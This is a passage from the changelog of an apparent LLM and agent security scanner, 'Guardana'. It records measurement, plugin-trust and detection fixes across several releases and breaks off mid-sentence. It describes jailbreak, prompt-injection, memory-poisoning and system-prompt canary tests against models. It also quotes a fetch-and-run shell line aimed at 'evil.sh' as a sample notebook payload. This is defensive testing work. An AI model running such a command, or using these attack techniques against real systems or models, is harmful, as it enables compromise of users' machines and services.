
- **Trials lines identify judge error.** Rules graded by `keyword` — the
  built-in jailbreak, injection and gradual-jailbreak rules — end their trials
  lines with `uncorrected — judge error not measured` until `keyword` is
  calibrated on the user's own corpus. Lines graded by `canary`, `tool_call`,
  `length` or `amplification` no longer say `grader error not corrected`:
  `keyword` checks a refusal phrase as a proxy with measurable error, while the
  other four compute the property they grade directly.
- **Trials rate correction.** Qualifying calibrations add a Rogan–Gladen
  corrected `ASR@K` or clean upper bound while keeping the raw figures. A trials
  line ends with its deterministic assessor, a corrected clause,
  `uncorrected — judge error not measured` with a reason, or just its assessor
  when it states no rate.
- **Saved calibration and run schemas.** Calibration schema 2 stores per-class
  counts and grader identity so a run can check whether correction applies.
  Manifest schema 8 records the correction decision and calibration fields with
  the run.
- **Corrected interval coverage.** The corrected interval uses the least
  favourable corner of the sensitivity and specificity 95% Wilson intervals
  instead of the delta method. Simulations showed that the delta method missed
  the upper-side target in up to 6.5% of runs and the lower-side target in up to
  4.5%, against 2.5% per side. The corner method stayed below 1%, at the cost of
  wider intervals.
- **Calibration file upgrades.** Recording with `--record` into a `schema 1`
  calibration file rewrites it as `schema 2`. A 0.27 build refuses to load a
  `schema 2` file (exit 3). Upgrade every Guardana install that reads the file
  together, or keep one calibration file per Guardana version.

## [0.27.0] - 2026-09-24 — a clean result states its trial count and upper bound

### Added

- **`--trials N` repeats eligible cases in `guardana probe`, `guardana monitor`
  and `guardana plan probe`.** Until now each prompt was sent once, so a clean
  result meant "not observed in one try" and a report without findings read as
  safe. Set `trials:` in `guardana.yaml`; the flag wins. Presets `ci`,
  `pre-training` and `monitor` keep `trials: 1`, so existing gates cost no more
  without an edit. We recommend `5` for a release gate. Each trial sends the
  same input as a fresh request, without shared history or agent memory. Target
  sampling settings stay unchanged. Single-turn YAML rules, scenarios, agent
  runs, `guardana.output.secrets` and `guardana.agent.excessive_tool_use` repeat.
  MCP and other protocol checks, trace rules and `stateful: true` scenarios run
  once per case; the report names them. Any failed attempt fails the case and
  produces one finding, such as `2 of 5 trials failed: …`. If none fail but a
  grader cannot decide, the case is unverified. Earlier failures survive budget
  exhaustion. The human report counts trials and bounds results over cases
  because attempts at one prompt are correlated. It says
  `static prompt set · no adaptive attacker ran`. Saved runs use schema `7`:
  assessments carry a `trial` number, `run.execution.trials` records the request,
  repeating rules store `trial_summary`, and `run.rules[].trials` becomes
  `declared_requests`. Version-6 runs migrate with one attempt per case and no
  recomputation. `guardana plan probe --trials N` prices attempts before sending;
  plan schema is `2`, and budget exit `6` remains. `guardana diff` exits `2`
  when trials per case change, separating added sampling from a regression.

### Changed

- **`README.md` drops its per-release Roadmap table and the paragraph below it.** Rows
  covered each minor release from 0.17 to the current one, plus `next` and `1.0`.
  `ROADMAP.md` (plan) and `CHANGELOG.md` (release history) were duplicated; `README.md`
  links both in its top link row and Documentation list. Manual release rewrites made it
  stale. `scripts/bump_version.py` ceases to require or rewrite `README.md`'s
  `*(current)*` marker; `test_docs_consistency.py` cuts two table tests; `RELEASING.md`
  and release checklist omit it.
- **`ROADMAP.md` puts repeated trials and judge-error correction first.** "Now" row 1
  widens suites, versioned datasets and assessors to include them; paired diff row 2
  rejects unequal trials, prints minimum detectable effect and adjusts for several gated
  suites. Row 3 retains opted-in redacted exchanges for `guardana run regrade` with a
  new assessor without target traffic; old rows 3-5 become 4-6. Clean results give trial
  counts; judge-graded rates correct for measured error or decline to gate.
  `guardana probe` ran once per prompt; `guardana calibrate` measures error but does
  not correct rates. Published evidence shows one sample understates attack success.
  "Next" item 3 replaces a fixed level per look with a confidence sequence. Reusable
  attack techniques and adaptive attackers are under "Researched after the foundations",
  behind repeated trials and judge-error correction. No code or behavior changed. See
  [`docs/design/audit-0.26-measurement.md`](https://github.com/guardana/guardana/blob/257b6bb98be678fc387d11ea92b180882c7c6a93/docs/design/audit-0.26-measurement.md).

## [0.26.1] - 2026-09-21 — a sitemap, beta metadata and the fixes of an audit

### Added

- **Generated `site/sitemap.xml` and `site/robots.txt` now describe the built tree.**
  Neither existed, and both returned 404 on the live site across over 210 built
  pages. `scripts/generate_sitemap.py` derives URLs from the built tree because a
  sitemap must claim that each URL answers a request; `docs/index.md` could not
  establish that. It omits `lastmod`, `changefreq` and `priority` because checkout
  modification times recorded when the clone happened, not when a page changed.
  The `--check` flag runs in `scripts/ci_local.sh` and `test_docs_consistency.py`, with
  checks that no URL ends in `.html` and every URL has a file behind it.
- **`CITATION.cff` now lets GitHub render a "Cite this repository" button.** The
  button was unavailable without the file.

### Changed

- **All five distributions now declare `Development Status :: 4 - Beta`.** Their
  metadata previously said `Development Status :: 3 - Alpha`, even though the
  README badge, `ROADMAP.md` and `docs/product-status.md` said beta. `keywords` now total
  13 instead of 5 and include mcp, model-context-protocol, agent-security,
  red-teaming, owasp, mitre-atlas, sarif, supply-chain-security and llm-security.
  The Documentation URL now points at https://guardana.dev/docs/ instead of
  duplicating Homepage at https://guardana.dev.
- **The README opening, landing page meta description and og:description now use
  text rewritten through `scripts/text_model.py`.** The GitHub repository description
  previously ran to 286 characters, so GitHub truncated it around 160 in search
  results; it is now 158 characters. The README now states that every published
  distribution carries signed build provenance verifiable with
  `gh attestation verify` plus a PEP 740 attestation on PyPI.

### Fixed

- **Unreadable artifacts now use `Verdict("inconclusive", 0.0, …)` through
  `unscanned_verdict`, not a finding with severity.** Six rules previously reported
  unreadable artifacts as LOW: `pickle_opcode`, `keras_lambda`, `chat_template`,
  `onnx_graph`, `hidden_instructions`, and `notebook_payload`. Four attached
  `lead_verdict`, whose outcome is "fail", and two attached nothing. A profile with
  `fail_on.severity: medium` therefore promoted a 28 GB model store with 102
  unreadable pickle members while reporting `unverified: 0`. Over the same tree,
  the same profile exited 0 on 0.26.0 and exits 2 now.
- **`fail_on_inconclusive` now treats missing knowledge as unthresholdable in both
  gates.** `core/gate.py` had compared unverified results with `fail_on.severity`,
  so LOW never cleared a medium bar; `diff/gate.py` repeated that category error.
  This changes gate outcomes: a run that passed can now exit 2, and `guardana diff`
  that exited 0 can now exit 1. The switch is off by default; `monitor`'s built-in
  preset turns it on. Before this fix, `guardana diff` could print
  "Worse than the previous run" over a blinded check and still exit 0.
- **Secrets in JSON comments are now detected without prefix false positives.**
  The report showed `matched LLM provider API key pattern: sk-cli…` on a BM25
  vocabulary with 2,458,944 keys and no API key. The reporter's evidence was right
  and their explanation was not: the tool's own redacted output pointed at adjacent
  JSON entries. The real cause was `sk-` plus 23 alphanumerics matching inside
  `risk-clinicalpredictionmodel`; it redacted to exactly `sk-cli…`, hiding the cause
  from the check that "17 tokens start with sk-". Every prefix now has a word-start
  anchor shared with `output/secrets` and `trace/secret_in_tool_argument`; a second
  JSON-string-scalar guard was removed before release because it silently dropped a
  key in a comment in `devcontainer.json` or `tsconfig.json`. Hits past column 200
  put a byte offset in `detail`, never the summary hashed by the finding fingerprint.
- **`hidden_instructions` now grades zero-width payloads by plausibility.** One
  U+200B in PDF-derived prose had produced a HIGH finding, although PDF extraction
  routinely inserts zero-width spaces. A bidi control or a Tags character is HIGH;
  so is a run of eight or more zero-width characters, or zero-width characters on a
  line already matching an override phrase. A lone zero-width space between two
  words is LOW. The threshold is eight because a zero-width channel carries one bit
  per character.
- **`notebook_payload` and `saved_model_ops` now report read-bound truncation as
  unscanned.** A 17 MB `.ipynb` containing
  `os.system("curl http://evil.sh | sh")` produced `0 finding(s)` and exit 0, while
  the same notebook at 10 MB produced a HIGH finding. The oversized notebook had
  returned as clean because it was too large to parse. `saved_model_ops` also read
  the truncation flag and discarded it, creating the same silence.
- **The terminal and JUnit now refuse to present an unverified run as green.** A run
  whose only news was unreadable input had printed `✓ No findings.`. JUnit had
  rendered `failures="0" skipped="1" errors="0"`, which dashboards read as a pass.
  The tick now has a sixth refusal, and JUnit counts an unverified run as an error.
  The terminal now shows both causes: an artifact rule's summary names the member or
  cap, while a graded rule's rationale names why the judge failed; either can be the
  specific one.
- **A relative `contracts:` path now resolves beside its profile.** It had resolved
  against the caller's working directory, so a committed profile worked from a
  repository root and failed from a hook or a CI step. Absolute paths are unchanged.
- **`probe` now rejects an uncomparable `--output` before spending anything.** The
  warning had arrived after the budget was spent against a live endpoint, costing
  GPU time or a metered API and forcing the run to be paid for twice. Only the
  terminal format is refused; SARIF and JUnit files remain valid for a code-scanning
  upload and a CI report reader, and neither concerns `diff`. `scan`,
  `analyze-trace`, and `import-observations` send no requests and keep the warning.
- **Authentication errors now name only flags accepted by the command.** A 401 from
  `target inspect` had advised `--adapter`, which only `probe` accepts. The 429
  message had named `--concurrency` the same way.
- **Every provider hit now carries its own label.** This release introduced the
  defect while anchoring the secret prefixes above, and the adversarial audit
  caught it before shipping. The
  merged per-pattern scans shared one binding, so every hit reported the last
  pattern's label. A GitHub token was therefore described as a provider API key.
- **Canonical links under `site/docs/` now use the extensionless URLs served by the
  host.** The `.html` forms returned 307 redirects, so canonical links contradicted
  their purpose. `sitegen.page.served_path` now supplies both canonical links and the
  sitemap, so the two cannot drift.

### Upgrading

Comparing a 0.26.0 run with a 0.26.1 run over the same tree reports the moved entries as
BLINDED, "a proven problem can no longer be graded, not fixed". Nothing went blind at
the upgrade: the tool was always blind to those artifacts and now says so. A baseline
waiver cannot cover them, because waivers move entries out of `findings` only.

## [0.26.0] - 2026-09-20 — one command writes a pack that already passes

### Added

- **`guardana new-pack` writes an installable pack that already passes.** One
  command produces a manifest, all four entry-point groups, one declarative rule per
  shape — single prompt, multi-step scenario, agent run — each carrying its finding,
  clean and inconclusive samples, a locator target and a test suite. The generated
  pack answers `guardana pack validate` and `guardana rule test` before a character
  is edited: a scaffold whose first verification is red teaches distrust at the
  moment an author has least context to judge the tool. Every generated rule plants
  a marker and grades whether it comes back, so its positive sample is evidence
  rather than the absence of a refusal. `--shape` narrows the catalogue and the
  manifest together; `--dir` chooses where to write. Names that would produce a pack
  the registry rejects are refused before anything is written, with the reason: the
  reserved `guardana.` rule namespace, a reserved target scheme, a name that is not
  a distribution or module name, and a name already installed here. A directory
  holding files is never written over, and there is no `--force`.
- **A fourth isolated gate step proves it.** `scripts/new_pack_check.py` scaffolds
  into an empty directory, installs the result with no cache beside this build's own
  packages, then validates the manifest by path, grades the rules scoped to the
  pack's own prefix, and runs the generated suite. It also hands the validator a
  manifest that lies, so the gate proves its own detector still works — a pack whose
  manifest never reached the wheel is otherwise reported as nothing to check rather
  than as broken.

### Fixed

- **`guardana new-rule` no longer scaffolds a rule that `guardana rule test`
  refuses.** Since 0.25.0 a declarative rule can carry its samples and an unsampled
  rule is reported as unchecked with exit `2`, so the one command that shows an
  author what a rule looks like was handing them a red first run and a rule
  without samples as the shape to copy. The template now writes a finding, a clean
  and an inconclusive sample for both evaluators, and the canary template plants a
  concrete placeholder marker so its positive sample is gradable.
- **`guardana pack validate` no longer reports "0 with problems" about a pack it
  never read.** An installed distribution that registers rules, evaluators, targets
  or catalogues but ships no `guardana-pack.yaml` was dropped before validation,
  and the command went indeterminate only when *no* manifest was found anywhere —
  which never happens, because the built-in pack always has one. A third party
  whose manifest missed the wheel therefore saw a clean verdict that belonged to
  somebody else's pack, while their own checks ran unvalidated. The command now
  names those packages and exits `2`; `guardana pack lock` already reported the
  same fact, from the same call.

### Changed

- **The ordered milestone was re-read against its sources and no item moved.**
  [`docs/design/audit-0.25-market.md`](https://github.com/guardana/guardana/blob/257b6bb98be678fc387d11ea92b180882c7c6a93/docs/design/audit-0.25-market.md) checked the
  frameworks, the telemetry conventions and the comparable projects a month after the
  audit that set the order. The editions that changed were already carried in the
  taxonomy catalogues, the GenAI telemetry conventions remain developmental in every
  span, and no comparable project shipped either of the two capabilities this
  milestone is built on. `guardana new-pack` gained a done-criterion naming the gate
  step that proves it, and the claim that a design document already existed for each
  of the first four remaining items is corrected, because the first one had none.

## [0.25.0] - 2026-09-19 — declarative rule samples expose false greens

### Added

- **Scenario fixtures can script one `replies:` string for every step.** The rule
  refuses a bare string or a reply count that differs from its step count, so
  each scripted conversation has a complete, unambiguous shape.
- **Agent-run fixtures can script one `turns:` entry per round trip.** Each turn
  records `say`, one offered tool in `call`, and mapping-valued `arguments`
  passed as compact JSON. Rules with `then:` require `then_turns:` for the
  second session, while rules without `then:` refuse that key. Scripts must end
  as the real run would: a turn without `call` or a call in
  `expect.forbidden_tools` must be last, and any other final call requires
  exactly `max_steps` turns. Missing turns raise `ScriptExhaustedError` and are
  reported as "could not run" with exit 2, preventing an omitted turn from
  repeating until truncation changes the intended outcome.
- **`guardana.core.testing` exposes `ScriptedAgentTransport` and
  `ScriptExhaustedError`.** `ScriptedAgentTransport` plays one written reply per
  round trip and one script per session, allowing agent runs to be tested from
  explicit scripts.
- **11 of 51 built-in rules are now fully sampled, up from 5.** Both scenarios
  and four of the five agent rules gained finding, clean, and inconclusive
  fixtures. `guardana.agent.tool_argument_scope` has finding and inconclusive
  fixtures but no clean one because `/tmp/session-42.log` contains `/tmp/`; an
  honest clean sample is graded as over-broad, while working around the path
  would test nothing.
- **Scenario and agent-run fixtures stay out of a rule's digest, as single-turn
  fixtures already did.** Sampling a rule is not a different test, so
  `guardana diff` does not report the sampled rules as changed definitions.

### Changed

- **`guardana rule test --write-corpus` writes only fixtures that produced a
  usable, confirmed corpus row.** A row now requires a `finding` or `clean`
  outcome, exactly one graded expectation, exactly one scripted reply from the
  fixture double, and a classification matching the declared outcome in this
  run. Every omission is counted by reason in the summary line, avoiding rows
  that cannot represent the fixture or its result.
- **Move project contact to contact@guardana.dev, with
  https://karauda.com/contact as the alternative.** This replaces hello@,
  security@, conduct@, and maintainers@guardana.io in the README, SECURITY.md,
  CODE_OF_CONDUCT.md, and package metadata so contact details stay consistent.
- **Rewrite the README as a shorter, simpler introduction to Guardana.** It now
  leads with the product's value, evidence model, and quickstart so new readers can
  decide faster whether it fits their security workflow.
- **The agent setup is rebuilt for daily agentic work, and it is gated.**
  `CLAUDE.md` shrinks from 512 lines to a budget of 150 and now holds only what
  every session needs; the traps of each code area moved to path-scoped
  `.claude/rules/`, the procedures to skills (`work`, `plan`, `build`, `gate`,
  `review`, `ship`, `auto`, `debug`, `refactor`, `research`, `docs`,
  `content-model`, `site-check`, `stack`, `release`), and the incidents behind
  every rule to `docs/maintainers/lessons.md` in their original wording. The
  subagents are tiered by cost (`scout`, `runner` on Haiku; `text-broker`,
  `browser` on Sonnet; `coder`, `reviewer`, `false-green-hunter` on Opus).
  `scripts/ci_local.sh` mirrors CI with one verdict line per gate and reports a
  gate it could not run as NOT RUN rather than green; `scripts/check_claude_setup.py`
  and `scripts/check_ops_catalogue.py` keep the setup and the new
  `docs/maintainers/ops-catalogue.md` in step with the tree; `scripts/guard_hook.py`
  refuses whole-tree staging, staged env files, attribution trailers and a push
  to `main` while the generated site is stale (the push is the deploy), and asks
  before a tag push or a direct `codex`/`agy` call; `scripts/text_model.py` is the
  one door to GPT and Gemini for reader-facing wording. Why: the file that is
  project law was loading 28 KB into every subagent, and nothing noticed when
  an instruction pointed at a path that had moved.
- `docs/work/` holds work in flight and is excluded from the documentation
  site; the `docs/superpowers/` exclusion it replaces was a leftover of a
  process this repository no longer uses.
- The collector page's "see also" no longer links the superseded domain-model
  design document; the persistence document it points at is the current one.

### Fixed

- **`--write-corpus` no longer writes a wrongly classified fixture with its
  declared label.** The fixture is left out instead of producing a mislabelled
  row while the command exits 1.
- **Corpus writing no longer takes the first scripted reply from a fixture that
  scripts several.** This prevents an innocuous opening turn from receiving the
  verdict produced for the final turn.
- **`guardana rule test` now reports refused rule sources and exits `2`.** A
  refusal previously appeared only as a warning, so passing loaded rules could make
  the whole pack appear to pass with exit `0`.
- **Two-session agent rules now grade failures in the first session.** A clean
  second session after the first was cut short or saved nothing is now
  `inconclusive`. This changes `guardana.agent.memory_poisoning` verdicts for
  those runs in the safe direction.
- **`--write-corpus` now records the first prompt the rule actually sent.** It
  previously wrote `fixture: <name>`, exposing the expected result to the judge
  and making `amplification` regrade a `guardana.prompt.cost_asymmetry` finding
  row as a pass.
- **An empty fixture `note:` is now treated as no note.** It previously became
  the text `None`.

### Security

- `anyio` moves from 4.14.1 to 4.14.2 in `uv.lock`. The dependency audit that
  runs on every push reported three advisories against 4.14.1 (a process-pool
  worker that can block on undrained stderr, IDNA 2003 host-name encoding in
  `TLSStream`, and `open_process` retaining the parent's supplementary groups).
  Whether any of them is reachable through the collector was not assessed; a
  security scanner whose own audit is red has no standing to fail anyone else's
  build on theirs.

## [0.24.0] - 2026-09-10 — custom targets become CLI inputs

### Added

- **Installed custom targets are selectable from the CLI.** A target pack may
  declare a unique lowercase `scheme` and implement
  `Target.from_locator(locator, *, options)`; users select it with
  `--target scheme://locator` and repeat non-secret settings with
  `--target-option key=value`. The same resolver now serves `scan`, baseline
  create/update, both plan modes, `probe`, `monitor`, `target inspect`, and
  `analyze-trace`. The command still owns the target kind: malformed, unknown,
  reserved, conflicting, or mismatched schemes are refused before a rule runs,
  and `doctor` lists the schemes that passed plugin trust. The isolated reference
  pack proves the installed entry point through a real CLI subprocess rather
  than only calling its Python class.
- **Custom endpoint targets have an explicit canary-construction protocol.**
  `SystemPromptPlanter.planting()` builds an isolated view per random marker and
  requires every view to share one budget and usage tally. Targets without the
  protocol record canary rules as skipped for missing capability instead of
  grading a marker nobody planted. `EndpointTarget` implements the protocol
  without changing the legacy probe path.
- **Extension API 2 names the locator contract while retaining API 1.** A pack
  using CLI locators declares `>=2,<3`; existing `>=1,<2` packs continue to load
  because compatibility is checked against every API edition this build still
  implements, not only the newest number.

### Changed

- **The roadmap now follows the evidence from a repository and market audit.**
  Target locators remain first; scenario/trajectory fixtures, `new-pack`,
  versioned suites, and paired statistics move ahead of output plugins. A
  bounded OpenTelemetry intake spike is accelerated after the measurement
  shapes settle, while live RAG no longer contradicts the ordered roadmap from
  the README. The audit records its sources, limitations, competitor baseline,
  dependencies, and 60-day validation plan in
  [`docs/design/audit-0.23-market.md`](https://github.com/guardana/guardana/blob/257b6bb98be678fc387d11ea92b180882c7c6a93/docs/design/audit-0.23-market.md).
- Target author and command guides document locator ownership, plugin trust,
  non-secret options, kind enforcement, planning without remote I/O, and the
  commands that accept custom artifact, endpoint, and trace targets. Five older
  design records now name the releases that implemented them instead of still
  claiming to ship “in the next release.”

### Fixed

- A custom artifact locator is retained verbatim in the run manifest. It is no
  longer passed through local-path relativization, which could reinterpret
  `scheme://…` as a checkout path and corrupt the target identity.

## [0.23.0] - 2026-09-02 — the extension surface held to its own contract

### Added

- **CodeQL runs as a second static-analysis signal, alongside `ruff`'s bandit
  family.** `ruff`'s `S` rules lint for known-bad patterns; they do no taint
  tracking, so a value that flows from an untrusted source to a dangerous sink
  through a few hops of ordinary-looking code is outside what a pattern linter
  can see. A security product should carry both signals rather than argue which
  one is better. `.github/workflows/codeql.yml` runs the analysis on every push
  to `main`, on every pull request, and once a week on a schedule, so a query
  update can surface a regression even between pushes. `permissions:` is
  least-privilege and explicit — `contents: read` and `security-events: write`,
  nothing else — and every action it calls is pinned by full commit SHA with the
  `# vN` tag in a comment, the same convention `ci.yml` and `release.yml` already
  use. CodeQL alerts do **not** block a merge in this cycle: they are not added
  to branch protection's required status checks, so the first run against the
  existing tree does not retroactively fail every open PR before anyone has
  triaged the initial backlog. See
  `docs/maintainers/github-setup.md` for the
  one-time repository setting this still depends on.

### Changed

- **`scripts/critical_coverage.py` gained ten more per-area floors, for areas that had
  none.** The aggregate gate (`fail_under = 90` in `pyproject.toml`) is one number over
  the whole tree; it lets a well-tested feature's coverage buy a pass for a parser or a
  query path nobody has exercised, in a subsystem the aggregate never has to name by
  itself. The ten new rows — `guardana/core/contract/`, `guardana/core/pack/`,
  `guardana/core/calibration/`, `guardana/testing/`, `guardana/cli/`,
  `guardana/report/`, `guardana/adapters/`, `guardana/rules/prompt/`,
  `guardana/rules/agent/`, `guardana/rules/trace/` — close that gap for the extension
  contract an author's proof runs through, the surface a user actually types against,
  and the three rule packs that had shipped with no floor of their own. Each is, per
  the module's own docstring, a **ratchet, not a target**: the value measured on this
  tree today, rounded down — never an aspirational number, and never rounded up.
  `guardana/cli/` is the case that mattered: it measured 91.998%, which floors to 91,
  not 92; a two-decimal display had rounded that to a deceptive "92.00%" first, and
  only re-reading the unrounded float — then confirming against the script's own
  check, which failed the freshly written floor by a tenth of a point — caught it
  before the wrong number shipped. `guardana/core/calibration/` measured the lowest of
  the ten, at 89.49%, the only one under ninety: it is the area that decides whether a
  judge's stated confidence is honest, so a gap there is a confidence score nobody has
  actually earned, not a crash — its floor is written at the measured 89 rather than
  smoothed up to the aggregate's 90. `.pre-commit-config.yaml`'s `pytest` hook now
  writes the JSON report the floors read
  (`uv run pytest --cov --cov-report=json:.coverage.json`), and a new
  `critical-coverage` local hook runs `scripts/critical_coverage.py` against it on
  `pre-push`, right after `pytest` and before `dogfood`, so a floor breach is caught
  locally at the same stage the other slow gates already run at, instead of only in CI.

### Fixed

- **`guardana plan scan` priced a file scan as unknown.** Every built-in artifact
  rule inherited `estimated_requests = None`, so the plan for a run that sends
  nothing printed "at least 19, at most 0 — plus 19 of unknown cost" — a sentence
  with no reading, about a scan whose manifest already records `requests: 0` as a
  measurement. `None` was the wrong kind of honesty: an artifact target has nothing
  to send a request to, so `Rule.estimated_requests` now defaults to `0` for
  `TargetKind.ARTIFACT` and stays `None` everywhere else, where whether a rule
  sends genuinely depends on the rule. `plan` now prints "requests: 0 — a file scan
  sends nothing" instead. The renderer first named that sentence from the numbers
  alone, and a complete, zero-request plan is not unique to a file scan — a
  `plan probe` that selects nothing (`--safety passive` refuses every shipped
  endpoint rule, since each declares at least `active`) reaches the same shape,
  and the shared renderer told it "a file scan sends nothing" about a run that
  never touched a file. It now takes the target's kind and prints "requests: 0 —
  no selected rule sends a request" for every kind but `ARTIFACT`. Held by
  `test_plan_static_cost.py` (the engine's default and the floor/ceiling math),
  `test_plan_scan_prices_a_file_scan_at_zero.py` (the scan sentence), and its
  neighbour `test_plan_probe_prints_the_endpoint_sentence_never_the_file_one`
  (the probe sentence, and that "file scan" never appears in it). The same
  change reached the published site late: `scripts/sitegen/explorer.py`'s
  `cost_bucket()` was written when `None` and a positive number were the only
  declared values, so `0 <= _CHEAP` filed every rule that now honestly declares
  zero under "Cost: 1 to 4 requests" — twenty-eight of the fifty-one shipped
  rules, all artifact rules that send nothing, listed on
  `site/docs/rules/by/cost-1-4.html` beside ones that genuinely send up to four.
  The explorer now carries a fourth bucket, `"zero"`, labelled "0 requests —
  sends nothing" so it cannot read as a cheap paid tier rather than a free one,
  with its own page at `site/docs/rules/by/cost-zero.html`. Held by
  `test_cost_bucket_keeps_a_declared_zero_out_of_the_cheapest_paid_band` in
  `scripts/tests/test_site_generator.py`.

  **That `0` was still the wrong kind of honesty: it made the claim on a rule's
  behalf the engine had never read.** Keying the default off `TargetKind.ARTIFACT`
  on the base class claimed zero requests for every artifact rule anywhere,
  third-party ones included — the property's own docstring had already named
  this exact mistake once, about the canary contract, a few paragraphs above
  where it then happened again. A pack with an artifact rule that does its own
  network I/O (demonstrated with a rule calling `urllib.request.urlopen` once
  per file) made `plan scan` print `requests: 0` and exit `0`; rebuilt with the
  pre-cycle default in the same process, the same plan reported `unknown_cost`
  and exited `3` instead. `Rule.estimated_requests` is back to `None` for every
  kind, artifact included, and the docstring is back to describing "unknown" —
  the engine cannot promise anything about a rule it has never seen. The honest
  zero for a file-reading rule now belongs to whoever actually wrote it: the 19
  built-in artifact rules declare it themselves, on a new
  `guardana.rules._base.ArtifactRule` — not a public extension point, so a
  third-party rule declares its own. A new gate,
  `test_no_shipped_artifact_rule_touches_the_network` in
  `guardana-rules/tests/test_scan_network.py`, runs every one of them over a
  fixture tree with outbound connections blocked at the socket layer, and fails
  by rule id if any of them ever tries to open one. `plan`'s artifact-branch
  sentence changed with it, from "a file scan sends nothing" — a claim about the
  target kind — to "every selected rule declares it sends nothing", a claim
  about what this measured.

- **The plugin trust policy was honoured by some commands and silently ignored by
  the rest.** `--plugins`/`--allow-plugin` decide whose installed Python a run is
  willing to import — a security control, not a convenience flag — but `baseline
  create`/`update` hard-coded `all`, `target inspect` and `calibrate` called
  `Registry.discover()` bare (the same thing spelled differently), `plan probe` had
  no lever for this at all, and `plan scan` only exposed the coarse `--no-plugins`
  toggle: none of these four could express `builtins`, `allowlist`, or name a
  distribution to trust. A control a user sets on `scan` and finds silently absent
  on `calibrate` is a control they believe they have. **The count was six, not the
  four an initial reading found**: `guardana rules` and `guardana taxonomy` called
  `Registry.discover()` bare too, unconditionally importing every installed entry
  point to build a catalogue listing instead of a scan — the same defect, just
  behind a different verb. Nothing in that first reading was wrong, exactly nothing
  looked at those two files; what caught them was the static gate itself, written
  to scan every file in `guardana.cli` for a bare `Registry.discover()` with no
  exception list, run once the first four were fixed, and left to fail loudly
  instead of being narrowed to pass. All six now resolve trust through the same
  `guardana.cli._plugins.resolve_trust` every already-correct discovering command
  uses, take the identical `--plugins`/`--allow-plugin` pair, and refuse an unknown
  mode before any network or file I/O — so an unknown mode on `target inspect` is a
  usage error (exit `3`) raised before the endpoint is ever contacted, rather than
  surfacing later as a connection failure. `plan scan` keeps `--no-plugins` as a
  deprecated alias, exactly like `scan` does. `import-observations` keeps its
  hard-coded `disabled` on purpose: it runs no rule at all, so there is no
  third-party code for a flag to trust or refuse, and its docstring now says so for
  the next audit.

- **Restricting what loads was still invisible in the result**, even after all six
  resolved the flag correctly: a refused entry point landed in
  `registry.load_errors`, but only `rules` and `taxonomy` ever printed it, so
  `plan scan --plugins disabled` reported "0 rule(s) would run" and "requests: 0 —
  a file scan sends nothing" with nothing on screen to say the run had loaded
  nothing rather than found nothing, and `calibrate --plugins disabled` refused an
  unregistered evaluator with an empty "known:" list and no reason for the reader
  to suspect trust rather than a typo. Worst was `target inspect --plugins
  disabled`: an empty registry made the unrunnable-rules count zero, and zero
  unrunnable rendered as **"Every endpoint rule can run against this target"** —
  a confident pass over a target nothing had actually judged, which is the single
  failure this repository's own rules exist to catch, reachable only because this
  task had just given the command the flag that empties the registry. One
  helper, `guardana.cli._plugins.warn_about_load_errors`, now prints the refusal
  to stderr — in each caller's own word for what failed to load, since a rule is
  not an evaluator is not a taxonomy provider — from every command that renders a
  result built from a discovered registry: the six above, plus `trace inspect`,
  `pack validate` and `pack lock`, whose trust resolution was already correct and
  which had stayed just as silent about a refusal. `target inspect`'s human-readable
  output now says plainly when zero rules were loaded to judge against, instead of
  reusing the sentence a genuine clean result prints; its JSON form still cannot
  make that distinction (`unrunnable_rules: []` reads the same for "nothing failed"
  and "nothing loaded") and is left that way on purpose, since closing it needs a
  schema version and a migration and cycle 0 changes no persisted schema. Held by
  `test_plugin_trust_is_one_policy.py` (one test scans every command's source for
  a bare `Registry.discover()` or a hard-coded trust-mode literal, with no
  exemption list, and a parametrised test drives all six through an unknown mode
  and a misplaced `--allow-plugin`) and three more, one per silent case:
  `target inspect` never claims a pass over zero rules, `plan scan` names the
  refused distribution, and `calibrate` names plugin trust rather than leaving an
  empty list to speak for itself. `test_trace_inspect_cli.py`, `test_pack_validate_cli.py`
  and `test_pack_lock_cli.py` each gained the matching stderr assertion for the three
  commands that only needed the new warning wired in.

  **Printing the refusal did not make the answer correct.** `warn_about_load_errors`
  made a restrictive `--plugins` mode visible on stderr; it did not stop three
  commands from computing an answer from the very registry the policy had just
  emptied and stating it as fact. `pack validate` built `registered` from that
  registry and printed "declares … and does not register them" for every pack —
  under `--plugins disabled` this had `guardana-rules` accusing itself of not
  registering the fifty-six rules it ships, at exit `1`, as if the manifest were
  wrong rather than the trust policy restrictive. `pack lock` had the sharper
  version: a lock is not a one-off report, it is a document a team keeps and reads
  on every CI run, and it wrote one anyway — `rules: {}, evaluators: [], targets:
  [], taxonomies: {}` for a pack that registers plenty, at exit `0`, indistinguishable
  from a genuinely empty build once the run that produced it is gone. `taxonomy
  <reference>` told the same lie in miniature: a reference an installed pack
  registers through `guardana.taxonomies`, refused by the policy, printed "no
  installed catalogue defines" it and exited `3` — the code for a bad command line
  — about a catalogue that was never absent, only unloaded. `trace inspect`'s
  evidence matrix read `0 rule(s)` in its "needed by" and "unlocks" columns
  identically whether a dimension truly licensed nothing or nothing had been
  loaded to ask, and unlike `target inspect` above, the correction lived only on
  stderr, invisible to a reader of the table alone. `validate` and `lock` now
  refuse the comparison outright whenever `registry.load_errors` is non-empty —
  exit `2`, `ExitCode.INDETERMINATE`, "the result could not be established" in its
  own words — rather than accuse a pack or persist a lock built on a registry this
  build did not fully load; `lock --check` takes the same refusal, so a refused
  extension is never reported `removed` ("is gone") either. `taxonomy` now says
  "no *loaded* catalogue defines … — N provider(s) were refused by plugin trust"
  and goes indeterminate too, instead of declaring the reference does not exist.
  `trace inspect` gets the sentence `target inspect` already had, in both
  renderers this time: the human table prints "0 rule(s) were loaded to judge
  this trace against … an absence of evidence" in-band, and its JSON form carries
  a new `trace_rules_loaded` count — unlike `target inspect`'s JSON, deliberately
  left alone above, `trace inspect`'s declares no `schema_version` of its own and
  was never a promise cycle 0's no-persisted-schema-changes rule covers.

  Two more of the same shape, smaller. `warn_about_load_errors`'s own warning
  printed the raw dataclass — `CheckError(source='builtin', stage='discovery',
  reason='…')` — instead of its fields, in the one place this cycle had just
  nominated as *the* place a refusal is shown; it now reads `source (stage):
  reason`, the shape `doctor` and `_rules_loading.py` already used. And `guardana
  rules --plugins disabled` exited `0` over an empty listing with nothing on
  either stream — missed because nothing rendering at all left nothing for a
  text-based check to catch — and now refuses the same way `rule test` refuses an
  unmatched selector: "no rule was loaded … which is not the same as nothing
  being installed", exit `2`.

  `test_pack_validate_cli.py`, `test_pack_lock_cli.py`, `test_taxonomy_cli.py` and
  `test_trace_inspect_cli.py` each gained the corrected assertion in place of the
